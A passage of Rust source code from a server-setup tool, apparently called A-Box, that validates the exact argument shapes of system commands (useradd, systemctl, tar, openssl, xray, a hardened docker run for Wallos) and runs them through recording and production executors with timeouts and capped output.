                args.get(5).copied(),
                Some("/usr/sbin/nologin" | "/sbin/nologin" | "/bin/false")
            );
            args.len() == 9
                && args[..5]
                    == [
                        "--system",
                        "--no-create-home",
                        "--home-dir",
                        "/nonexistent",
                        "--shell",
                    ]
                && shell_ok
                && args[6] == "--gid"
                && args[7] == args[8]
                && ABOX_SERVICE_USERS.contains(&args[8])
        }
        "adduser" => {
            let shell_ok = |v: Option<&str>| {
                matches!(
                    v,
                    Some("/usr/sbin/nologin" | "/sbin/nologin" | "/bin/false")
                )
            };
            // BusyBox/Alpine shape.
            (args.len() == 8
                && args[..4] == ["-S", "-D", "-H", "-s"]
                && shell_ok(args.get(4).copied())
                && args[5] == "-G"
                && args[6] == args[7]
                && ABOX_SERVICE_USERS.contains(&args[7]))
                // Debian adduser shape.
                || (args.len() == 9
                    && args[..5]
                        == [
                            "--system",
                            "--no-create-home",
                            "--home",
                            "/nonexistent",
                            "--shell",
                        ]
                    && shell_ok(args.get(5).copied())
                    && args[6] == "--ingroup"
                    && args[7] == args[8]
                    && ABOX_SERVICE_USERS.contains(&args[8]))
        }
        "userdel" | "groupdel" | "deluser" | "delgroup" => {
            args.len() == 1 && ABOX_SERVICE_USERS.contains(&args[0])
        }
        "mkswap" | "swapon" | "swapoff" => args == ["/swapfile"],
        "timedatectl" => args == ["set-ntp", "true"],
        "sysctl" => args == ["--system"],
        "xray" => {
            // API server is loopback with a configurable port
            // (default 10085; leg4 conflict fix): exactly
            // 127.0.0.1:<1-65535>, never another host.
            let api_server = |v: &str| {
                v.strip_prefix("127.0.0.1:")
                    .and_then(|p| p.parse::<u16>().ok())
                    .is_some_and(|p| p >= 1)
            };
            args == ["vlessenc"]
                || (args.len() == 6
                    && args[..3] == ["api", "statsquery", "--server"]
                    && api_server(args[3])
                    && args[4] == "-pattern"
                    && args[5] == "user>>>")
                || (args.len() == 7
                    && args[..3] == ["api", "rmu", "--server"]
                    && api_server(args[3])
                    && args[4] == "-tag"
                    && !args[5].is_empty()
                    && !args[5].starts_with('-')
                    && !args[6].is_empty()
                    && !args[6].starts_with('-'))
                || (args.len() == 5
                    && args[..3] == ["api", "rmi", "--server"]
                    && api_server(args[3])
                    && !args[4].is_empty()
                    && !args[4].starts_with('-'))
                || (args.len() == 4
                    && args[..3] == ["run", "-test", "-config"]
                    && !args[3].starts_with('-')
                    && !args[3].split('/').any(|c| c == ".."))
        }
        // Exact shapes for the formerly blanket-allowed programs
        // (leg2 residual 5). Only the argv forms A-Box bodies
        // actually build pass.
        "systemctl" => {
            let unit_ok = |u: &str| {
                !u.is_empty()
                    && !u.starts_with('-')
                    && u.bytes().all(|b| {
                        b.is_ascii_alphanumeric() || matches!(b, b'@' | b'.' | b'_' | b'-')
                    })
            };
            args == ["daemon-reload"]
                || (matches!(
                    args.first().copied(),
                    Some("is-active" | "is-enabled" | "is-failed")
                ) && ((args.len() == 2 && unit_ok(args[1]))
                    || (args.len() == 3 && args[1] == "--quiet" && unit_ok(args[2]))))
                || (args.first().copied() == Some("show")
                    && args.len() == 5
                    && args[1] == "-p"
                    && args[2] == "ActiveState"
                    && args[3] == "--value"
                    && unit_ok(args[4]))
                || (matches!(
                    args.first().copied(),
                    Some("start" | "stop" | "restart" | "reload" | "enable" | "disable")
                ) && ((args.len() == 2 && unit_ok(args[1]))
                    || (args.len() == 3 && args[1] == "--now" && unit_ok(args[2]))))
        }
        "tar" => {
            // --force-local first (N-25): a colon in the archive
            // path is never remote-shell syntax. Legacy shapes
            // without it stay valid for recorded plans.
            let force_local = args.first() == Some(&"--force-local");
            let a: &[&str] = if force_local { &args[1..] } else { args };
            // ds71: without --force-local, GNU tar reads host:path
            // (colon before any slash) as a remote archive. Real
            // callers pass absolute paths or "-"; refuse the
            // remote shape in the validator itself.
            let archive_ok = |v: &str| {
                force_local
                    || v == "-"
                    || v.starts_with('/')
                    || !v.split('/').next().is_some_and(|head| head.contains(':'))
            };
            (a.len() == 2 && a[0] == "-tf" && !a[1].starts_with('-') && archive_ok(a[1]))
                || (a.len() == 5
                    && a[0] == "-xf"
                    && !a[1].starts_with('-')
                    && archive_ok(a[1])
                    && a[2] == "-C"
                    && !a[3].starts_with('-')
                    && !a[4].starts_with('-')
                    && !a[4].starts_with('/')
                    && !a[4].split('/').any(|c| c == ".."))
                || (a.len() == 6
                    && a[0] == "-xf"
                    && !a[1].starts_with('-')
                    && archive_ok(a[1])
                    && a[2] == "-C"
                    && !a[3].starts_with('-')
                    && a[4] == "--"
                    && !a[5].starts_with('-')
                    && !a[5].starts_with('/')
                    && !a[5].split('/').any(|c| c == ".."))
        }
        "unzip" => {
            (args.len() == 2 && matches!(args[0], "-Z1" | "-l") && !args[1].starts_with('-'))
                || (args.len() == 3
                    && args[0] == "-p"
                    && !args[1].starts_with('-')
                    && !args[2].starts_with('-')
                    && !args[2].starts_with('/')
                    && !args[2].split('/').any(|c| c == ".."))
        }
        "openssl" => {
            (args.len() == 3
                && args[0] == "rand"
                && args[1] == "-hex"
                && args[2]
                    .parse::<u32>()
                    .is_ok_and(|n| (1..=10_000_000).contains(&n)))
                // Strict Reality SNI patrol probe (N-39): the one
                // s_client shape bootstrap_guard::sni_probe_tier
                // builds -- ALPN h2 + hostname/chain verification
                // pinned, no -brief (its stderr summary has no
                // ALPN line, so tier A was unreachable live).
                || (args.len() == 10
                    && args[0] == "s_client"
                    && args[1] == "-connect"
                    && args[3] == "-servername"
                    && args[5] == "-alpn"
                    && args[6] == "h2"
                    && args[7] == "-verify_hostname"
                    && args[8] == args[4]
                    && args[9] == "-verify_return_error"
                    // H-07: dest may be host:8443 (patrol_targets
                    // parses non-443 ports); host must equal the
                    // -servername/-verify_hostname value and the
                    // port a canonical 1-65535 decimal.
                    && args[2].rsplit_once(':').is_some_and(|(host, port)| {
                        host == args[4]
                            && port.parse::<u16>().is_ok_and(|n| {
                                n >= 1 && port == n.to_string()
                            })
                            && !host.is_empty()
                            && host.contains('.')
                            && host.bytes().all(|b| {
                                b.is_ascii_alphanumeric() || matches!(b, b'-' | b'.')
                            })
                            && !host.starts_with(['-', '.'])
                            && !host.ends_with(['-', '.'])
                            && !host.contains("..")
                    })
                    && !args[4].starts_with('-'))
                || (args.first().copied() == Some("x509")
                    && args.get(1).copied() == Some("-noout")
                    && ((args.len() == 5
                        && matches!(
                            args[2],
                            "-enddate"
                                | "-startdate"
                                | "-subject"
                                | "-issuer"
                                | "-serial"
                                | "-fingerprint"
                        )
                        && args[3] == "-in"
                        && !args[4].starts_with('-'))
                        || (args.len() == 6
                            && args[2] == "-checkend"
                            && args[3].parse::<u64>().is_ok()
                            && args[4] == "-in"
                            && !args[5].starts_with('-'))))
        }
        "cloudflared" => args == ["--version"],
        "wgcf" => args == ["register", "--accept-tos"] || args == ["generate"],
        _ => true,
    };
    if ok {
        Ok(())
    } else {
        Err(io::Error::new(
            io::ErrorKind::InvalidInput,
            format!("{base} argv refused: only the A-Box guard shapes are allowed"),
        ))
    }
}

/// `docker` is whitelisted for Wallos only (S1 live install hit
/// "program not whitelisted: docker", rc4). Docker is effectively
/// root, so blanket-allow would void the whitelist: only the two
/// argv shapes main.rs builds for Wallos pass --
/// `docker rm -f wallos` and the hardened `docker run` launch
/// (fixed name/label/restart, cap-drop + security-opt, TZ env,
/// 1-2 publications of container port 80, db/logos volumes under
/// one data dir, a Wallos image, nothing after the image).
/// Literals mirror wallos_acme's WALLOS_* constants; duplicated
/// here because this file is also mounted standalone by tests
/// without the wallos_acme module.
fn validate_wallos_docker_argv(argv: &[&str]) -> io::Result<()> {
    let err = || {
        io::Error::new(
            io::ErrorKind::InvalidInput,
            "docker argv refused: only the Wallos install/remove command shapes are allowed",
        )
    };
    let args = &argv[1..];
    if args == ["rm", "-f", "wallos"] {
        return Ok(());
    }
    let mut i = 0usize;
    fn expect(args: &[&str], i: &mut usize, tok: &str) -> bool {
        if args.get(*i) == Some(&tok) {
            *i += 1;
            true
        } else {
            false
        }
    }
    for tok in [
        "run",
        "-d",
        "--name",
        "wallos",
        "--restart",
        "unless-stopped",
        "--label",
        "com.alariclin.abox.managed=true",
    ] {
        if !expect(args, &mut i, tok) {
            return Err(err());
        }
    }
    // Hardening pairs, in launch order; at least one of each.
    let mut cap_drops = 0usize;
    while expect(args, &mut i, "--cap-drop") {
        if !expect(args, &mut i, "NET_RAW") {
            return Err(err());
        }
        cap_drops += 1;
    }
    let mut security_opts = 0usize;
    while expect(args, &mut i, "--security-opt") {
        if !expect(args, &mut i, "no-new-privileges:true") {
            return Err(err());
        }
        security_opts += 1;
    }
    if cap_drops == 0 || security_opts == 0 {
        return Err(err());
    }
    if !expect(args, &mut i, "-e") {
        return Err(err());
    }
    let Some(tz) = args.get(i).and_then(|a| a.strip_prefix("TZ=")) else {
        return Err(err());
    };
    if !valid_wallos_tz(tz) {
        return Err(err());
    }
    i += 1;
    // 1 publication, plus the optional IPv6 second one; both must
    // publish the same host port to container 80/tcp.
    let mut host_port: Option<u16> = None;
    let mut publications = 0usize;
    while expect(args, &mut i, "-p") {
        let Some(port) = args.get(i).and_then(|s| wallos_port_spec_host_port(s)) else {
            return Err(err());
        };
        if host_port.is_some_and(|p| p != port) {
            return Err(err());
        }
        host_port = Some(port);
        publications += 1;
        i += 1;
    }
    if !(1..=2).contains(&publications) {
        return Err(err());
    }
    if !expect(args, &mut i, "-v") {
        return Err(err());
    }
    let Some(dir) = args
        .get(i)
        .and_then(|s| wallos_volume_dir(s, "db", "/var/www/html/db"))
    else {
        return Err(err());
    };
    i += 1;
    if !expect(args, &mut i, "-v") {
        return Err(err());
    }
    let Some(dir2) = args
        .get(i)
        .and_then(|s| wallos_volume_dir(s, "logos", "/var/www/html/images/uploads/logos"))
    else {
        return Err(err());
    };
    if dir2 != dir {
        return Err(err());
    }
    i += 1;
    // Image last, no command/args after it.
    match args.get(i) {
        Some(image) if valid_wallos_image(image) && i + 1 == args.len() => Ok(()),
        _ => Err(err()),
    }
}

/// Mirror of wallos_acme::valid_wallos_image.
fn valid_wallos_image(image: &str) -> bool {
    if let Some(hex) = image.strip_prefix("sha256:") {
        return hex.len() == 64 && hex.bytes().all(|b| b.is_ascii_hexdigit());
    }
    if let Some(rest) = image.strip_prefix("bellamy/wallos@sha256:") {
        return rest.len() == 64 && rest.bytes().all(|b| b.is_ascii_hexdigit());
    }
    if let Some(tag) = image.strip_prefix("bellamy/wallos:") {
        return !tag.is_empty()
            && tag.len() <= 128
            && tag
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-'))
            && tag.as_bytes()[0].is_ascii_alphanumeric();
    }
    false
}

/// Mirror of wallos_acme's TZ validation.
fn valid_wallos_tz(tz: &str) -> bool {
    !tz.is_empty()
        && tz.len() <= 64
        && !tz.starts_with('/')
        && !tz.split('/').any(|p| p.is_empty() || p == "." || p == "..")
        && tz
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-' | b'+' | b'/' | b'.'))
}

/// Host port of a Wallos publication `bind:hostport:80/tcp`
/// (IPv6 bind bracketed, `::` wildcard unbracketed as
/// `:::hostport:80/tcp`); None for any other shape.
fn wallos_port_spec_host_port(spec: &str) -> Option<u16> {
    let rest = spec.strip_suffix(":80/tcp")?;
    let (bind, port_str) = rest.rsplit_once(':')?;
    if port_str.is_empty() || !port_str.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    let port: u16 = port_str.parse().ok()?;
    if port == 0 || port.to_string() != port_str {
        return None;
    }
    let bind_ok = if let Some(inner) = bind.strip_prefix('[').and_then(|b| b.strip_suffix(']')) {
        inner.parse::<std::net::Ipv6Addr>().is_ok()
    } else {
        bind.parse::<IpAddr>().is_ok()
    };
    bind_ok.then_some(port)
}

/// Data dir of a Wallos volume `{dir}/{leaf}:{container_path}`;
/// dir must be absolute, colon-free (docker -v separator) and
/// free of `..` components, mirroring WallosSpec::validate.
fn wallos_volume_dir<'a>(spec: &'a str, leaf: &str, container_path: &str) -> Option<&'a str> {
    let dir = spec.strip_suffix(&format!("/{leaf}:{container_path}"))?;
    if !dir.starts_with('/')
        || dir.ends_with('/')
        || dir.contains(':')
        || dir.chars().any(|c| c.is_control())
        || dir.split('/').any(|p| p == "..")
    {
        return None;
    }
    Some(dir)
}

/// The only environment pair an Executor may inject (N-50):
/// apt must never block on a debconf prompt, and hardened_command
/// clears the inherited environment, so the caller cannot pass
/// it through. Anything else is refused, never silently dropped
/// or forwarded.
fn validate_exec_env(envs: &[(&str, &str)]) -> io::Result<()> {
    for (k, v) in envs {
        if (*k, *v) != ("DEBIAN_FRONTEND", "noninteractive") {
            return Err(io::Error::new(
                io::ErrorKind::InvalidInput,
                format!("executor env {k} refused (only DEBIAN_FRONTEND=noninteractive)"),
            ));
        }
    }
    Ok(())
}

pub trait Executor {
    /// Run argv with validated extra environment pairs (see
    /// validate_exec_env). Default: validate, then run_stdin
    /// (test doubles that never exec a real apt); Record logs the
    /// pairs, Real sets them on the child.
    fn run_env(&mut self, argv: &[&str], envs: &[(&str, &str)]) -> io::Result<String> {
        validate_exec_env(envs)?;
        self.run_stdin(argv, b"")
    }
    /// Run argv (no shell), feed stdin, return stdout on success.
    /// Default delegates to run() and drops stdin/stdout, so legacy
    /// impls that only define run() keep compiling; Record/Real
    /// override this. Implement at least one of run/run_stdin.
    fn run_stdin(&mut self, argv: &[&str], _stdin: &[u8]) -> io::Result<String> {
        self.run(argv)?;
        Ok(String::new())
    }
    /// Like run_stdin but a non-zero exit is Ok((false, stdout));
    /// spawn failures (NotFound etc.) stay Err. For probes
    /// (is-active, firewall-cmd --state, iptables -C).
    fn run_status(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<(bool, String)> {
        match self.run_stdin(argv, stdin) {
            Ok(s) => Ok((true, s)),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Err(e),
            Err(e) => Ok((false, e.to_string())),
        }
    }
    fn run(&mut self, argv: &[&str]) -> io::Result<()> {
        self.run_stdin(argv, b"").map(|_| ())
    }
    /// Like run_status but returns the numeric exit code
    /// (-1 = signal). For callers whose contract distinguishes
    /// codes (rc-service status 3/16/32 = inactive vs other =
    /// unknown; autorecover latch logic). Default folds to
    /// 0/1; RealExecutor returns the real code.
    #[allow(dead_code)] // autorecover leg; standalone harnesses may not call it
    fn run_rc(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<(i32, String)> {
        let (ok, out) = self.run_status(argv, stdin)?;
        Ok((if ok { 0 } else { 1 }, out))
    }
    /// run_status plus stderr: callers that must distinguish a
    /// benign diagnostic ("no crontab for root") from a real read
    /// failure. Default folds the error text into stderr.
    #[allow(dead_code)] // used by bin instance; standalone test crates may not call it
    fn run_status_stderr(
        &mut self,
        argv: &[&str],
        stdin: &[u8],
    ) -> io::Result<(bool, String, String)> {
        match self.run_stdin(argv, stdin) {
            Ok(s) => Ok((true, s, String::new())),
            Err(e) if e.kind() == io::ErrorKind::NotFound => Err(e),
            Err(e) => Ok((false, String::new(), e.to_string())),
        }
    }
    /// Run with a working directory (wgcf writes its account /
    /// profile into cwd). Default ignores the directory; Record
    /// and Real override.
    #[allow(dead_code)] // used by bin instance; standalone test crates may not call it
    fn run_in_dir(&mut self, dir: &Path, argv: &[&str]) -> io::Result<String> {
        let _ = dir;
        self.run_stdin(argv, b"")
    }
    fn log(&self) -> Vec<String>;
}

/// Sandbox executor: records argv in order, returns canned responses.
/// Tuple shape kept for main.rs compatibility (RecordExecutor(vec![]),
/// exec.0 = command log). Canned responses / stdin captures ride in
/// the same vec as \u{1}-prefixed magic entries, filtered by log();
/// main never creates them, so exec.0 stays a pure command log there.
pub struct RecordExecutor(pub Vec<String>);

const RESP_MAGIC: &str = "\u{1}resp\t";
const FAIL_MAGIC: &str = "\u{1}fail\t";
const STDIN_MAGIC: &str = "\u{1}stdin\t";

impl RecordExecutor {
    pub fn new() -> Self {
        Self(Vec::new())
    }
    /// Canned stdout for the first argv whose joined form starts
    /// with `prefix`.
    #[cfg(test)] // canned-response seam for tests
    pub fn respond(mut self, prefix: &str, stdout: &str) -> Self {
        self.0.push(format!("{RESP_MAGIC}{prefix}\t{stdout}"));
        self
    }
    #[cfg(test)] // canned-failure seam for tests
    pub fn fail_on(mut self, prefix: &str, msg: &str) -> Self {
        self.0.push(format!("{FAIL_MAGIC}{prefix}\t{msg}"));
        self
    }
    #[cfg(test)] // stdin capture readback for tests
    pub fn stdin_log(&self) -> Vec<String> {
        self.0
            .iter()
            .filter_map(|e| e.strip_prefix(STDIN_MAGIC).map(str::to_string))
            .collect()
    }
}

impl Default for RecordExecutor {
    fn default() -> Self {
        Self::new()
    }
}

impl Executor for RecordExecutor {
    fn run_stdin(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<String> {
        validate_argv(argv)?;
        let joined = argv.join(" ");
        // Resolve canned response before mutating the log.
        let mut canned: Option<Result<String, String>> = None;
        for e in &self.0 {
            for (magic, is_err) in [(RESP_MAGIC, false), (FAIL_MAGIC, true)] {
                if let Some(rest) = e.strip_prefix(magic) {
                    if let Some((prefix, payload)) = rest.split_once('\t') {
                        if joined.starts_with(prefix) && canned.is_none() {
                            canned = Some(if is_err {
                                Err(payload.to_string())
                            } else {
                                Ok(payload.to_string())
                            });
                        }
                    }
                }
            }
        }
        self.0.push(joined.clone());
        self.0
            .push(format!("{STDIN_MAGIC}{}", String::from_utf8_lossy(stdin)));
        tx::fault("exec")?;
        match canned {
            Some(Ok(s)) => Ok(s),
            Some(Err(m)) => Err(io::Error::other(format!("{joined}: {m}"))),
            None => Ok(String::new()),
        }
    }
    fn run_env(&mut self, argv: &[&str], envs: &[(&str, &str)]) -> io::Result<String> {
        validate_exec_env(envs)?;
        let out = self.run_stdin(argv, b"")?;
        if !envs.is_empty() {
            let prefix = envs
                .iter()
                .map(|(k, v)| format!("{k}={v}"))
                .collect::<Vec<_>>()
                .join(" ");
            if let Some(last) = self.0.iter_mut().rev().find(|e| !e.starts_with('\u{1}')) {
                *last = format!("{prefix} {}", last.clone());
            }
        }
        Ok(out)
    }
    fn run_in_dir(&mut self, dir: &Path, argv: &[&str]) -> io::Result<String> {
        let out = self.run_stdin(argv, b"")?;
        if let Some(last) = self.0.iter_mut().rev().find(|e| !e.starts_with('\u{1}')) {
            *last = format!("cd {} && {}", dir.display(), last.clone());
        }
        Ok(out)
    }
    fn log(&self) -> Vec<String> {
        self.0
            .iter()
            .filter(|e| !e.starts_with('\u{1}'))
            .cloned()
            .collect()
    }
}

/// Per-stream capture cap for RealExecutor. Every legitimate
/// capture here is a status/JSON/text reply (downloads go to a
/// file via curl -o); 8 MiB is generous headroom, and anything
/// past it is a runaway/hostile child, not data to buffer.
pub const MAX_EXEC_OUTPUT_BYTES: usize = 8 << 20;

/// Read a pipe to EOF storing at most `cap + 1` bytes. Past the
/// cap the stream is still drained (discarding) so the child
/// never blocks on a full pipe, but memory stays bounded even
/// for a detached reader thread after a timeout kill. Returns
/// (stored bytes, exceeded_cap).
fn read_capped<R: Read>(mut pipe: R, cap: usize) -> io::Result<(Vec<u8>, bool)> {
    let mut buf: Vec<u8> = Vec::new();
    let mut chunk = [0u8; 64 * 1024];
    let mut exceeded = false;
    loop {
        match pipe.read(&mut chunk) {
            // A read error is not EOF: returning the partial
            // buffer as success would fake a complete reply.
            Err(e) if e.kind() == io::ErrorKind::Interrupted => continue,
            Err(e) => return Err(e),
            Ok(0) => break,
            Ok(n) => {
                if buf.len() <= cap {
                    let keep = (cap + 1 - buf.len()).min(n);
                    buf.extend_from_slice(&chunk[..keep]);
                    if keep < n || buf.len() > cap {
                        exceeded = true;
                    }
                } else {
                    exceeded = true;
                }
            }
        }
    }
    Ok((buf, exceeded))
}

/// Production executor: direct exec (never a shell), piped stdio,
/// hard timeout with kill, stdout/stderr each capped at
/// MAX_EXEC_OUTPUT_BYTES (overflow is an error, never a silently
/// truncated success). Default timeout 30s; downloads should
/// construct with a longer one.
pub struct RealExecutor {
    pub log: Vec<String>,
    pub timeout: Duration,
}

impl Default for RealExecutor {
    fn default() -> Self {
        Self::new()
    }
}

impl RealExecutor {
    pub fn new() -> Self {
        Self {
            log: Vec::new(),
            timeout: Duration::from_secs(30),
        }
    }
    pub fn with_timeout(timeout: Duration) -> Self {
        Self {
            log: Vec::new(),
            timeout,
        }
    }
    fn spawn_collect(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<(i32, String, String)> {
        self.spawn_collect_dir(argv, stdin, None)
    }
    fn spawn_collect_dir(
        &mut self,
        argv: &[&str],
        stdin: &[u8],
        dir: Option<&Path>,
    ) -> io::Result<(i32, String, String)> {
        self.spawn_collect_env(argv, stdin, dir, &[])
    }
    fn spawn_collect_env(
        &mut self,
        argv: &[&str],
        stdin: &[u8],
        dir: Option<&Path>,
        envs: &[(&str, &str)],
    ) -> io::Result<(i32, String, String)> {
        validate_argv_inner(argv, true)?;
        validate_exec_env(envs)?;
        self.log.push(argv.join(" "));
        let mut cmd = crate::safe_open::hardened_command(argv[0]);
        for (k, v) in envs {
            cmd.env(k, v);
        }
        {
            use std::os::unix::process::CommandExt;
            cmd.process_group(0);
        }
        cmd.args(&argv[1..]);
        if let Some(dir) = dir {
            cmd.current_dir(dir);
        }
        let mut child = cmd
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .stderr(Stdio::piped())
            .spawn()?;
        let mut child_stdin = child.stdin.take().expect("piped stdin");
        let stdin_owned = stdin.to_vec();
        let (wtx, wrx) = std::sync::mpsc::channel::<()>();
        std::thread::spawn(move || {
            let _ = child_stdin.write_all(&stdin_owned);
            let _ = wtx.send(());
        });
        let out_pipe = child.stdout.take().expect("piped stdout");
        let (otx, orx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = otx.send(read_capped(out_pipe, MAX_EXEC_OUTPUT_BYTES));
        });
        let err_pipe = child.stderr.take().expect("piped stderr");
        let (etx, erx) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let _ = etx.send(read_capped(err_pipe, MAX_EXEC_OUTPUT_BYTES));
        });
        let child_pid = child.id() as libc::pid_t;
        let deadline = Instant::now()
            .checked_add(self.timeout)
            .unwrap_or_else(Instant::now);
        let status = loop {
            match child.try_wait() {
                Ok(Some(st)) => break st,
                Ok(None) if Instant::now() >= deadline => {
                    unsafe { libc::killpg(child.id() as libc::pid_t, libc::SIGKILL) };
                    let _ = child.kill();
                    let _ = child.wait();
                    // Do NOT join the pipe threads: a grandchild that
                    // inherited stdout/stderr keeps the pipes open
                    // long after the child dies. Detached threads
                    // exit when the pipes finally close; their
                    // buffers are capped.
                    return Err(io::Error::new(
                        io::ErrorKind::TimedOut,
                        format!("{} timed out after {:?}", argv.join(" "), self.timeout),
                    ));
                }
                Ok(None) => std::thread::sleep(Duration::from_millis(1)),
                Err(e) => {
                    unsafe { libc::killpg(child.id() as libc::pid_t, libc::SIGKILL) };
                    let _ = child.kill();
                    let _ = child.wait();
                    return Err(e);
                }
            }
        };
        // Bounded pipe drain: the child exited, but a grandchild
        // holding stdout/stderr/stdin must not hang us past a
        // short grace (the old unbounded join did exactly that).
        let grace_end = Instant::now() + Duration::from_millis(500);
        let wait = |end: Instant| end.saturating_duration_since(Instant::now());
        let timed_out = |what: &str| {
            io::Error::new(
                io::ErrorKind::TimedOut,
                format!("{} {what} pipe held open after exit", argv.join(" ")),
            )
        };
        // b20: on grace expiry kill the whole group before
        // returning -- the child is reaped but a pipe-holding
        // grandchild is still in its group (pgid cannot be
        // reused while it lives), and leaving it leaks the
        // reader/writer threads and fds on every such call.
        // setsid escapees still leak -- accepted residual.
        if wrx.recv_timeout(wait(grace_end)).is_err() {
            unsafe { libc::killpg(child_pid, libc::SIGKILL) };
            return Err(timed_out("stdin"));
        }
        let (out_bytes, out_exceeded) = match orx.recv_timeout(wait(grace_end)) {
            Ok(r) => r?,
            Err(_) => {
                unsafe { libc::killpg(child_pid, libc::SIGKILL) };
                return Err(timed_out("stdout"));
            }
        };
        let (err_bytes, err_exceeded) = match erx.recv_timeout(wait(grace_end)) {
            Ok(r) => r?,
            Err(_) => {
                unsafe { libc::killpg(child_pid, libc::SIGKILL) };
                return Err(timed_out("stderr"));
            }
        };
        if out_exceeded || err_exceeded {
            let stream = if out_exceeded { "stdout" } else { "stderr" };
            return Err(io::Error::new(
                io::ErrorKind::InvalidData,
                format!(
                    "{} {stream} exceeds {} MiB capture cap; output truncated, refusing",
                    argv.join(" "),
                    MAX_EXEC_OUTPUT_BYTES >> 20
                ),
            ));
        }
        // Stdout is parsed by callers: non-UTF8 must be an
        // error, not replacement-char masking that a parser
        // could misread as a valid reply (leg2 residual 6).
        // Stderr only feeds error messages, so it stays lossy.
        let stdout = String::from_utf8(out_bytes).map_err(|_| {
            io::Error::new(
                io::ErrorKind::InvalidData,
                format!("{} stdout is not valid UTF-8", argv.join(" ")),
            )
        })?;
        let stderr = String::from_utf8_lossy(&err_bytes).into_owned();
        Ok((status.code().unwrap_or(-1), stdout, stderr))
    }
}

impl Executor for RealExecutor {
    fn run_env(&mut self, argv: &[&str], envs: &[(&str, &str)]) -> io::Result<String> {
        let (code, stdout, stderr) = self.spawn_collect_env(argv, b"", None, envs)?;
        if code == 0 {
            Ok(stdout)
        } else {
            let tail: String = stderr.trim().chars().take(512).collect();
            Err(io::Error::other(format!(
                "{} failed: {tail}",
                argv.join(" ")
            )))
        }
    }
    fn run_stdin(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<String> {
        let (code, stdout, stderr) = self.spawn_collect(argv, stdin)?;
        if code == 0 {
            Ok(stdout)
        } else {
            let tail: String = stderr.trim().chars().take(512).collect();
            let out_tail: String = stdout.trim().chars().take(256).collect();
            Err(io::Error::other(format!(
                "{} failed: {tail} {out_tail}",
                argv.join(" ")
            )))
        }
    }
    fn run_status(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<(bool, String)> {
        let (code, stdout, _stderr) = self.spawn_collect(argv, stdin)?;
        Ok((code == 0, stdout))
    }
    fn run_rc(&mut self, argv: &[&str], stdin: &[u8]) -> io::Result<(i32, String)> {
        let (code, stdout, _stderr) = self.spawn_collect(argv, stdin)?;
        Ok((code, stdout))
    }
    fn run_status_stderr(
        &mut self,
        argv: &[&str],
        stdin: &[u8],
    ) -> io::Result<(bool, String, String)> {
        let (code, stdout, stderr) = self.spawn_collect(argv, stdin)?;
        Ok((code == 0, stdout, stderr))
    }
    fn run_in_dir(&mut self, dir: &Path, argv: &[&str]) -> io::Result<String> {
        let (code, stdout, stderr) = self.spawn_collect_dir(argv, b"", Some(dir))?;
        if code == 0 {
            Ok(stdout)
        } else {
            let tail: String = stderr.trim().chars().take(512).collect();
            Err(io::Error::other(format!(
                "{} failed: {tail}",
                argv.join(" ")
            )))
        }
    }
    fn log(&self) -> Vec<String> {
        self.log.clone()
    }
}

// ---------------------------------------------------------------- Firewall

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum IptablesVariant {
    Legacy,
    Nft,
    Unknown,
}

#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub enum FwBackend {
    Iptables(IptablesVariant),
    Nftables,
    Ufw,
    Firewalld,
}

impl FwBackend {
    pub fn name(&self) -> &'static str {
        match self {
            FwBackend::Iptables(IptablesVariant::Legacy) => "iptables-legacy",
            FwBackend::Iptables(IptablesVariant::Nft) => "iptables-nft",
            FwBackend::Iptables(IptablesVariant::Unknown) => "iptables",
            FwBackend::Nftables => "nftables",
            FwBackend::Ufw => "ufw",
            FwBackend::Firewalld => "firewalld",
        }
    }
    pub fn parse(s: &str) -> Option<Self> {
        Some(match s.trim() {
            "iptables-legacy" => FwBackend::Iptables(IptablesVariant::Legacy),
            "iptables-nft" => FwBackend::Iptables(IptablesVariant::Nft),
            "iptables" => FwBackend::Iptables(IptablesVariant::Unknown),
            "nftables" | "nft" => FwBackend::Nftables,
            "ufw" => FwBackend::Ufw,
            "firewalld" => FwBackend::Firewalld,
            _ => return None,
        })
    }
    fn iptables_bins(&self) -> (&'static str, &'static str, &'static str, &'static str) {
        // (v4, v6, v4-restore, v6-restore)
        match self {
            FwBackend::Iptables(IptablesVariant::Legacy) => (
                "iptables-legacy",
                "ip6tables-legacy",
                "iptables-legacy-restore",
                "ip6tables-legacy-restore",
            ),
            FwBackend::Iptables(IptablesVariant::Nft) => (
                "iptables-nft",
                "ip6tables-nft",
                "iptables-nft-restore",
                "ip6tables-nft-restore",
            ),
            _ => (
                "iptables",
                "ip6tables",
                "iptables-restore",
                "ip6tables-restore",
            ),
        }
    }
}

#[derive(Clone, Debug)]
pub struct FwSpec {
    pub proxy_ports: Vec<u16>,
    /// Union of all per-port sources (compat / gating).
    pub allowed_sources: Vec<String>,
    /// Per-port allowed sources (N-02): different ports may carry
    /// different specified-IP lists; the registry merges by port.
    /// An entry with empty sources = explicitly unrestricted port.
    pub port_sources: Vec<(u16, Vec<String>)>,
    /// Every SSH port that must stay reachable (N-27).
    pub ssh_ports: Vec<u16>,
}

impl FwSpec {
    pub fn new(proxy_ports: &[u16], allowed_sources: &[String]) -> io::Result<Self> {
        Self::with_ssh_port(proxy_ports, allowed_sources, 22)
    }
    pub fn with_ssh_port(
        proxy_ports: &[u16],
        allowed_sources: &[String],
        ssh_port: u16,
    ) -> io::Result<Self> {
        Self::with_ssh_ports(proxy_ports, allowed_sources, &[ssh_port])
    }
    pub fn with_ssh_ports(
        proxy_ports: &[u16],
        allowed_sources: &[String],
        ssh_ports: &[u16],
    ) -> io::Result<Self> {
        if ssh_ports.is_empty() || ssh_ports.contains(&0) || proxy_ports.contains(&0) {
            return Err(io::Error::new(io::ErrorKind::InvalidInput, "port 0"));
        }
        let mut ssh_ports: Vec<u16> = ssh_ports.to_vec();
